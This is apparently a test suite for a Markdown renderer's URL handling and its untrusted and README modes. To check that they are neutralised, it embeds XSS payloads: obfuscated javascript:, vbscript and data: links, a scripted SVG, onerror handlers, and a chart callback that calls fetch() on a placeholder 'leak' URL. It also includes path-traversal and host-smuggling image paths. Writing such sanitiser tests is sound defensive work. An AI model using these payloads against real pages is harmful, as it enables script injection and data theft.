// =============================================================================
// MIT License
// Copyright (c) 2026 Aparavi Software AG
// =============================================================================

/**
 * MarkdownRenderer URL handling: relative sources resolve against `baseUrl`,
 * same-origin artifact paths are admitted, scriptable URLs stay stripped, and
 * without a base nothing changes. Untrusted mode shows raw HTML as text,
 * fetches no image and draws no chart or HTML frame; default mode is unchanged.
 */

import assert from 'node:assert/strict';
import { test } from 'node:test';
import { renderToStaticMarkup } from 'react-dom/server';

import { stripFunctionStrings } from './ChartRenderer';
import { lazyWithPlain } from './lazyWithPlain';
import { MarkdownRenderer, readmeImageAllowed } from './MarkdownRenderer';

/** The markup once the parts loaded on demand (the highlighter, the chart drawing) are in. */
async function loadedMarkup(element: JSX.Element): Promise<string> {
	// The first render asks for them
	renderToStaticMarkup(element);
	await Promise.all([import('./CodeHighlighter'), import('./ChartCanvas')]);
	await new Promise((resolve) => setImmediate(resolve));
	return renderToStaticMarkup(element);
}

const README_URL = '/pipelines/acme.docBrain/v3/README.md';

test('code and charts show as plain text until their libraries load, then drawn', async () => {
	const content = ['```js', 'const a = 1;', '```', '', '```chartjs', '{"type":"bar","data":{"labels":["a"],"datasets":[]}}', '```'].join('\n');
	const element = <MarkdownRenderer content={content} />;

	// First render of the process: nothing on demand is loaded yet
	const before = renderToStaticMarkup(element);
	assert.match(before, /<code[^>]*>const a = 1;<\/code>/);
	assert.match(before, /<pre[^>]*>\{&quot;type&quot;:&quot;bar&quot;/);
	assert.doesNotMatch(before, /<canvas\b|class="token"/);

	const after = await loadedMarkup(element);
	assert.match(after, /class="token"/);
	assert.match(after, /<canvas\b/);
});

test('a library that failed to load is asked for again by the next mount', async () => {
	let online = false;
	const Part = lazyWithPlain<object>(async () => {
		if (!online) throw new Error('offline');
		return { default: () => <b>drawn</b> };
	}, () => <i>plain</i>);
	const mount = async () => {
		const markup = renderToStaticMarkup(<Part />);
		await new Promise((resolve) => setImmediate(resolve));
		return markup;
	};

	await mount();
	online = true;
	// This mount shows the plain version while it asks again
	assert.match(await mount(), /<i>plain<\/i>/);
	assert.match(await mount(), /<b>drawn<\/b>/);
});

test('a relative image source resolves against the base URL directory', () => {
	const markup = renderToStaticMarkup(<MarkdownRenderer content="![shot](./assets/shot.png)" baseUrl={README_URL} />);
	assert.match(markup, /src="\/pipelines\/acme\.docBrain\/v3\/assets\/shot\.png"/);
});

test('a relative link resolves against the base URL and is followed', () => {
	const markup = renderToStaticMarkup(<MarkdownRenderer content="[docs](docs/guide.md)" baseUrl={README_URL} />);
	assert.match(markup, /href="\/pipelines\/acme\.docBrain\/v3\/docs\/guide\.md"/);
});

test('an artifact path is admitted as an image source and as a link', () => {
	const markup = renderToStaticMarkup(<MarkdownRenderer content={'![a](/pipelines/x/v1/a.png)\n\n[b](/apps/y/v2/README.md)'} />);
	assert.match(markup, /src="\/pipelines\/x\/v1\/a\.png"/);
	assert.match(markup, /href="\/apps\/y\/v2\/README\.md"/);
});

test('scriptable URLs are stripped, with and without a base', () => {
	for (const baseUrl of [undefined, README_URL]) {
		const markup = renderToStaticMarkup(<MarkdownRenderer content={'[x](javascript:alert(1))\n\n<img src="data:text/html,evil">\n\n[y](vbscript:evil)'} baseUrl={baseUrl} />);
		assert.doesNotMatch(markup, /javascript:/);
		assert.doesNotMatch(markup, /data:text\/html/);
		assert.doesNotMatch(markup, /vbscript:/);
	}
});

test('a page-relative path that is not an artifact path is not a followed link', () => {
	// Today's behaviour: the anchor renderer follows http(s)/mailto/tel and
	// artifact paths only; any other path keeps its text and drops the href.
	const markup = renderToStaticMarkup(<MarkdownRenderer content="[x](/settings/account)" />);
	assert.doesNotMatch(markup, /href=/);
	assert.match(markup, />x</);
});

test('without a base URL a relative image source is left as written', () => {
	const markup = renderToStaticMarkup(<MarkdownRenderer content="![shot](./assets/shot.png)" />);
	assert.match(markup, /src="\.\/assets\/shot\.png"/);
});

test('data:image sources still pass', () => {
	const markup = renderToStaticMarkup(<MarkdownRenderer content='<img src="data:image/png;base64,QUJD">' baseUrl={README_URL} />);
	assert.match(markup, /src="data:image\/png;base64,QUJD"/);
});

test('resolution keeps the base shape and leaves absolute and fragment URLs alone', () => {
	// A path-only base gives a path-only result, `..` included.
	assert.match(renderToStaticMarkup(<MarkdownRenderer content="![i](../icon.svg)" baseUrl="/apps/a/v1/docs/README.md" />), /src="\/apps\/a\/v1\/icon\.svg"/);
	// An absolute base gives an absolute result.
	assert.match(renderToStaticMarkup(<MarkdownRenderer content="![i](icon.svg)" baseUrl="https://rr.example/apps/a/v1/README.md" />), /src="https:\/\/rr\.example\/apps\/a\/v1\/icon\.svg"/);
	// An absolute source is never rebased; a fragment link stays a fragment.
	assert.match(renderToStaticMarkup(<MarkdownRenderer content="![i](https://other.example/x.png)" baseUrl={README_URL} />), /src="https:\/\/other\.example\/x\.png"/);
	assert.match(renderToStaticMarkup(<MarkdownRenderer content="[s](#section)" baseUrl={README_URL} />), />s</);
});

test('a scheme-relative source keeps its host under either base shape', () => {
	// A path-only base cannot know the scheme: the result stays scheme-relative, never cut down to a path.
	assert.match(renderToStaticMarkup(<MarkdownRenderer content="![i](//cdn.example/shot.png)" baseUrl={README_URL} />), /src="\/\/cdn\.example\/shot\.png"/);
	// An absolute base lends its scheme.
	assert.match(renderToStaticMarkup(<MarkdownRenderer content="![i](//cdn.example/shot.png)" baseUrl="https://rr.example/apps/a/v1/README.md" />), /src="https:\/\/cdn\.example\/shot\.png"/);
});

test('a scheme-relative link stays clickable under a path-only base', () => {
	// No page scheme here (no window): https is the scheme a network-path
	// reference gets, under either base shape and with none
	for (const baseUrl of [undefined, README_URL, 'https://rr.example/apps/a/v1/README.md']) {
		assert.match(renderToStaticMarkup(<MarkdownRenderer content="[Guide](//docs.example/guide)" baseUrl={baseUrl} />), /href="https:\/\/docs\.example\/guide"/);
	}
});

test('a foreign origin never qualifies as an artifact path, artifact-shaped or not', () => {
	// The anchor renderer follows it because it is https (today's rule), not
	// because of the artifact rule: a path that only LOOKS like an artifact on
	// another origin gets no special admission.
	const markup = renderToStaticMarkup(<MarkdownRenderer content="[x](https://evil.example/pipelines/x/v1/a.png)" />);
	assert.match(markup, /href="https:\/\/evil\.example\/pipelines\/x\/v1\/a\.png"/);
	assert.match(markup, /rel="noopener noreferrer"/);
});

const CHART = ['```chartjs', '{"type":"bar","data":{"labels":["a"],"datasets":[{"label":"n","data":[1]}]}}', '```'].join('\n');

/** Any element attribute that makes the browser fetch a URL when the markup is mounted. */
const FETCHING_ATTR = /<[a-z][^>]*\s(?:src|srcset|srcdoc|poster|background|data)=/i;

test('untrusted: images make no request and show their alt text', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content={'![a cat](http://example.test/cat.png)\n\n<img src="http://example.test/raw.png" alt="raw">'} />);
	assert.doesNotMatch(html, /<img\b/i);
	assert.doesNotMatch(html, FETCHING_ATTR);
	assert.doesNotMatch(html, /url\(/i);
	assert.match(html, /a cat/);
});

test('untrusted: an image with no alt text still shows a marked placeholder', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content="![](http://example.test/i.png)" />);
	assert.doesNotMatch(html, /<img\b/i);
	assert.match(html, /<span\b[^>]*title="Image not loaded"[^>]*>image<\/span>/);
});

test('untrusted: an image-only link keeps visible text', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content="[![](http://example.test/i.png)](http://example.test/x)" />);
	assert.doesNotMatch(html, /<img\b/i);
	assert.match(html, /<a\b[^>]*href="http:\/\/example\.test\/x"[^>]*>\s*<span\b[^>]*>image<\/span>\s*<\/a>/);
});

test('untrusted: alt text is set apart from the words around it', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content="see ![logo](http://example.test/l.png)here" />);
	assert.match(html, /see <span\b[^>]*title="Image not loaded"[^>]*>logo<\/span>here/);
});

test('untrusted: raw HTML shows as text', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content="before <b>bold</b> after" />);
	assert.doesNotMatch(html, /<b>/);
	assert.match(html, /&lt;b&gt;bold&lt;\/b&gt;/);
});

test('untrusted: a chartjs block still draws, on a canvas', async () => {
	const html = await loadedMarkup(<MarkdownRenderer untrusted content={CHART} />);
	assert.match(html, /<canvas\b/i);
	assert.doesNotMatch(html, FETCHING_ATTR);
});

test('untrusted: a chart config holding an image URL or a function string fetches nothing', async () => {
	// A URL where Chart.js takes a point style, a CSS url() in a color, and a function string in a callback
	const hostile = {
		type: 'line',
		data: { labels: ['a'], datasets: [{ label: 'n', data: [1], pointStyle: 'http://example.test/p.png', backgroundColor: 'url(http://example.test/bg.png)' }] },
		options: { plugins: { tooltip: { callbacks: { label: "function () { fetch('http://example.test/leak') }" } } } },
	};
	const html = await loadedMarkup(<MarkdownRenderer untrusted content={['```chartjs', JSON.stringify(hostile), '```'].join('\n')} />);
	assert.match(html, /<canvas\b/i);
	assert.doesNotMatch(html, FETCHING_ATTR);
	assert.doesNotMatch(html, /example\.test/);

	// The config the chart is drawn from is plain data: the function string is gone, and a string
	// is never loaded as an image (Chart.js draws an image point style only from an image object)
	const drawn = stripFunctionStrings(hostile) as typeof hostile;
	assert.equal(drawn.options.plugins.tooltip.callbacks.label, undefined);
	assert.equal(typeof drawn.data.datasets[0].pointStyle, 'string');
});

test('untrusted: no scriptable or unknown link scheme survives, however it is spelled', () => {
	const content = [
		'[a](javascript:alert(1))',
		'[b](JaVaScRiPt:alert(1))',
		'[c](&#x6A;avascript:alert(1))',
		'[d](javascript&colon;alert(1))',
		'<javascript:alert(1)>',
		'[e][ref]',
		'[f](vbscript:msgbox(1))',
		'[g](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)',
		'[h](tel:+15551234)',
		'',
		'[ref]: javascript:alert(1)',
	].join('\n\n');
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content={content} />);
	assert.doesNotMatch(html, /href="[^"]*(?:script|data|tel):/i);
	// Each keeps its words
	for (const text of ['>a<', '>b<', '>c<', '>d<', '>e<', '>f<', '>g<', '>h<']) assert.ok(html.includes(text), `missing ${text}`);
});

test('untrusted: data: and SVG images, inline SVG and its script make no element', () => {
	const content = [
		'![png](data:image/png;base64,QUJD)',
		'![svg](data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=)',
		'<img src="data:image/svg+xml,%3Csvg%3E%3C/svg%3E" alt="raw">',
		'<svg><script>alert(1)</script><image href="http://example.test/x.png"/></svg>',
	].join('\n\n');
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content={content} />);
	assert.doesNotMatch(html, /<(?:img|svg|image|script)\b/i);
	assert.doesNotMatch(html, FETCHING_ATTR);
	assert.match(html, />png</);
	assert.match(html, />svg</);
});

test('untrusted: an HTML comment shows as text and hides nothing', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content={'before <!-- <img src="http://example.test/x.png" onerror="alert(1)"> --> after'} />);
	assert.doesNotMatch(html, /<img\b/i);
	assert.doesNotMatch(html, /<!--/);
	assert.match(html, /&lt;!--/);
});

test('untrusted: a multi-line HTML block shows as text, every element in it inert', () => {
	const content = ['<div onclick="alert(1)">', '<script>alert(1)</script>', '<img src="http://example.test/x.png">', '<iframe src="http://example.test/"></iframe>', '</div>'].join('\n');
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content={content} />);
	assert.doesNotMatch(html, /<(?:div onclick|script|img|iframe)\b/i);
	assert.doesNotMatch(html, FETCHING_ATTR);
	assert.match(html, /&lt;script&gt;/);
});

test('inheritText: a note keeps its own color: no inline color on the wrapper or its paragraphs', () => {
	const html = renderToStaticMarkup(
		<div style={{ color: 'rgb(1, 2, 3)', fontSize: '0.75rem' }}>
			<MarkdownRenderer untrusted inheritText content={'first\n\nsecond with `code`'} />
		</div>,
	);
	// The renderer's own wrapper (the second div) sets no style, and no paragraph or code sets a color or a size
	assert.match(html, /^<div style="color:rgb\(1, 2, 3\);font-size:0.75rem"><div>/);
	// (a whole property name: inline code's background-color is its box, not a text color)
	assert.doesNotMatch(html, /<(?:p|code) style="(?:[^"]*;)?(?:color|font-size):/);
});

test('inheritText: a table takes the note color and size too', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted inheritText content={'| a | b |\n|---|---|\n| 1 | 2 |'} />);
	assert.match(html, /<table\b/);
	assert.doesNotMatch(html, /<(?:table|th|td) style="[^"]*(?:color|font-size)/);
	// Default mode keeps its own table sizes and header color
	const own = renderToStaticMarkup(<MarkdownRenderer content={'| a | b |\n|---|---|\n| 1 | 2 |'} />);
	assert.match(own, /<th style="[^"]*font-size:12px[^"]*color:var\(--rr-text-secondary\)/);
	assert.match(own, /<td style="[^"]*font-size:12px/);
});

test('inheritText: a code block keeps its typeface but takes the note size', async () => {
	const html = await loadedMarkup(<MarkdownRenderer untrusted inheritText content={'```js\nconst a = 1;\n```'} />);
	assert.match(html, /font-size:inherit/);
	assert.doesNotMatch(html, /font-size:12px/);
});

test('default: the wrapper and paragraphs set their own color and size, as before', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer content="text" />);
	assert.match(html, /^<div style="font-size:13px;line-height:1.6;color:var\(--rr-text-primary\)/);
	assert.match(html, /<p style="margin:4px 0;color:var\(--rr-text-primary\)">/);
});

test('untrusted: an html block shows as code, not a live frame', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer untrusted content={'```html\n<img src="http://example.test/x.png">\n```'} />);
	assert.doesNotMatch(html, /<iframe\b/i);
	assert.doesNotMatch(html, FETCHING_ATTR);
	assert.match(html, /example\.test/);
});

test('default: raw HTML, images, and chartjs blocks still render', async () => {
	const html = await loadedMarkup(<MarkdownRenderer content={`before <b>bold</b> after\n\n![a cat](http://example.test/cat.png)\n\n${CHART}`} />);
	assert.match(html, /<b>bold<\/b>/);
	assert.match(html, /<img\b[^>]*src="http:\/\/example\.test\/cat\.png"/);
	assert.match(html, /<canvas\b/i);
});

// =============================================================================
// README MODE: a third party's published document
// =============================================================================

test('readmeImageAllowed: our artifact store or an inline data:image, nothing else', () => {
	for (const src of ['/apps/acme.brandy/v1/shot.png', '/pipelines/acme.docs/v3/a.png', '/apps/a/v1/../v2/b.png', 'data:image/png;base64,QUJD']) {
		assert.equal(readmeImageAllowed(src), true, src);
	}
	for (const src of [
		'https://tracker.example/pixel.png',
		'//tracker.example/apps/x.png',
		'/settings/x.png',
		// A dot segment that climbs out of the artifact routes, however it is spelled
		'/apps/../x.png',
		'/pipelines/../../x.png',
		'/apps/%2e%2e/x.png',
		'/apps/..\\x.png',
		'/\\tracker.example/apps/x.png',
		// A tab or newline the parser drops, leaving another host's authority
		'/\t/tracker.example/apps/x.png',
		'/\n/tracker.example/apps/x.png',
		'https://tracker.example/apps/x.png',
		'http://artifact.invalid.tracker.example/apps/x.png',
		'data:/apps/x.png',
		'javascript:/apps/x.png',
		// The stand-in origin written out in full: relative only
		'http://artifact.invalid/apps/x.png',
		'HTTP://ARTIFACT.INVALID/apps/x.png',
		'data:text/html,x',
		'',
		undefined,
	]) {
		assert.equal(readmeImageAllowed(src), false, String(src));
	}
});

test('readme: a remote image shows as its alt text; artifact and inline images render', () => {
	const html = renderToStaticMarkup(
		<MarkdownRenderer readme content={'![remote](https://tracker.example/p.png)\n\n![shot](./shot.png)\n\n![inline](data:image/png;base64,QUJD)'} baseUrl={README_URL} />,
	);
	assert.doesNotMatch(html, /tracker\.example/);
	assert.match(html, /<span\b[^>]*title="Image not loaded"[^>]*>remote<\/span>/);
	assert.match(html, /<img\b[^>]*src="\/pipelines\/acme\.docBrain\/v3\/shot\.png"/);
	assert.match(html, /<img\b[^>]*src="data:image\/png;base64,QUJD"/);
});

test('readme: a <picture> with a remote srcset falls back to its checked <img>', () => {
	const html = renderToStaticMarkup(
		<MarkdownRenderer readme content={'<picture><source srcset="https://tracker.example/a.webp"><img src="/apps/a/v1/a.png" alt="pic"></picture>'} />,
	);
	assert.doesNotMatch(html, /<source\b|srcset|tracker\.example/i);
	assert.match(html, /<img\b[^>]*src="\/apps\/a\/v1\/a\.png"/);
});

test('readme: an image path that climbs out of /apps/ is refused, as is a link that does', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer readme content={'![escape](/apps/../x.png)\n\n[esc](/apps/../settings)'} />);
	assert.doesNotMatch(html, /<img\b/);
	assert.match(html, />escape<\/span>/);
	assert.doesNotMatch(html, /href="\/apps\/\.\./);
	assert.match(html, />esc</);
});

test('readme: its HTML renders sanitized, an html block shows as code, and a chart still draws', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer readme content={`<b>bold</b>\n\n\`\`\`html\n<p>x</p>\n\`\`\`\n\n${CHART}`} />);
	assert.match(html, /<b>bold<\/b>/);
	assert.doesNotMatch(html, /<iframe\b/i);
	assert.match(html, /<canvas\b/i);
});

test('readme with untrusted: untrusted wins, so even an artifact image is held back', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer readme untrusted content={'![shot](/apps/a/v1/a.png)\n\n<b>bold</b>'} />);
	assert.doesNotMatch(html, /<img\b|<b>/);
	assert.match(html, />shot<\/span>/);
});

test('inline code is styled as a span; a fenced or indented block with no language is not', () => {
	// react-markdown 10 passes no `inline` flag: a span is code with no language class and no newline
	const span = renderToStaticMarkup(<MarkdownRenderer content="run `npm test` now" />);
	assert.match(span, /<code style="background-color:var\(--rr-bg-widget\);[^"]*font-size:12px[^"]*">npm test<\/code>/);

	// A block with no language keeps its <pre>, so its line breaks show
	for (const block of ['```\nplain\ntext\n```', '    plain\n    text']) {
		const html = renderToStaticMarkup(<MarkdownRenderer content={block} />);
		assert.match(html, /<pre><code>plain\ntext\n<\/code><\/pre>/, block);
		assert.doesNotMatch(html, /<code style=/, block);
	}

	// A block with a language draws its own box, with no <pre> around it
	const highlighted = renderToStaticMarkup(<MarkdownRenderer content={'```js\nconst a = 1;\n```'} />);
	assert.doesNotMatch(highlighted, /<pre\b/);
});

test('a chart with no list of datasets, or an unknown type, shows as an error or a bar chart and never throws', () => {
	const chart = (config: string) => renderToStaticMarkup(<MarkdownRenderer content={`\`\`\`chartjs\n${config}\n\`\`\``} />);
	for (const data of ['{"labels":["a"]}', '{"datasets":null}', '{"datasets":[null]}', '"x"']) assert.match(chart(`{"type":"bar","data":${data}}`), /datasets/);
	assert.match(chart('{"type":"constructor","data":{"labels":["a"],"datasets":[{"data":[1]}]}}'), /<canvas|<pre/);
});

test('a fence with nothing in it yet shows no text', () => {
	assert.doesNotMatch(renderToStaticMarkup(<MarkdownRenderer content={'```js\n```'} />), /undefined/);
});

test('inheritText: inline code keeps its typeface and box but takes the note color and size', () => {
	const html = renderToStaticMarkup(<MarkdownRenderer inheritText content="run `npm test` now" />);
	assert.match(html, /<code style="background-color:var\(--rr-bg-widget\);[^"]*font-family:var\(--rr-font-mono, monospace\)">npm test<\/code>/);
	assert.doesNotMatch(html, /font-size:12px|color:var\(--rr-text-primary\)/);
});

test('no renderer leaves the hast node on an element as node="[object Object]"', () => {
	const content = 'run `x`\n\n```\nblock\n```\n\n```js\nconst a = 1;\n```\n\n![shot](/apps/a/v1/a.png)\n\n[link](https://example.com)';
	for (const props of [{}, { inheritText: true }, { untrusted: true }, { readme: true }]) {
		const html = renderToStaticMarkup(<MarkdownRenderer {...props} content={content} />);
		assert.doesNotMatch(html, /\bnode=/, JSON.stringify(props));
	}
});
